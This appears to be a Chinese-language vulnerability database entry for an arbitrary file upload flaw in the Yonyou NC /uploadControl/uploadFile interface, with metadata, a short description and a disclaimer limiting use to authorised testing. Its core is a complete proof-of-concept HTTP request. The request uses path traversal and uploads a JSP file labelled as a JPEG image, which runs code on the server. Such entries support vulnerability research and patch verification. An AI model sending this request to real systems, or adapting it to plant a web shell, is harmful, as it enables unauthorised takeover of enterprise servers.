---
title: 用友NC /uploadControl/uploadFile 接口存在任意文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: 用友
product: 用友NC
published: '2023-10-07'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/f90ad123-e18d-45a1-ba24-89b7877d8e6e
biupoc_url: https://poc.biu.life/ti/8wYajSWHSd9HIROYSMsEExoDgWgJn_qUofWsvJeqyDa2n7hFw-37iauNa9-O-a8Opj_bZtmuoq5e27fvj4VrcTFfC3cczA-FHvCGXQZQAhBr0oKMYVmVkuEFk1Johg
references: []
---

# 用友NC /uploadControl/uploadFile 接口存在任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8wYajSWHSd9HIROYSMsEExoDgWgJn_qUofWsvJeqyDa2n7hFw-37iauNa9-O-a8Opj_bZtmuoq5e27fvj4VrcTFfC3cczA-FHvCGXQZQAhBr0oKMYVmVkuEFk1Johg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：用友NC
- **收录日期**：2023-10-07
- **PoC 状态**：Public

## 描述

用友 NC uploadControl_uploadFile 存在任意文件上传漏洞，攻击者可利用该漏洞获取服务器权限。

## PoC

```http
POST /mp/initcfg/../uploadControl/uploadFile HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 6.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2228.0 Safari/537.36
Accept-Encoding: gzip, deflate
Accept: */*
Connection: close
Content-Type: multipart/form-data; boundary=----WebKitFormBoundarygcflwtei
Content-Length: 369

------WebKitFormBoundarygcflwtei
Content-Disposition: form-data; name="file"; filename="oopwxv.jsp"
Content-Type: image/jpeg

<% out.println("HelloWorldTest");new java.io.File(application.getRealPath(request.getServletPath())).delete();%>
------WebKitFormBoundarygcflwtei
Content-Disposition: form-data; name="submit"

上传
------WebKitFormBoundarygcflwtei--
```

独立文件：[`pocs/2023/2023_用友nc-uploadcontrol-uploadfile-接口存在任意文件上传漏洞.http`](../../pocs/2023/2023_用友nc-uploadcontrol-uploadfile-接口存在任意文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/f90ad123-e18d-45a1-ba24-89b7877d8e6e
- 无
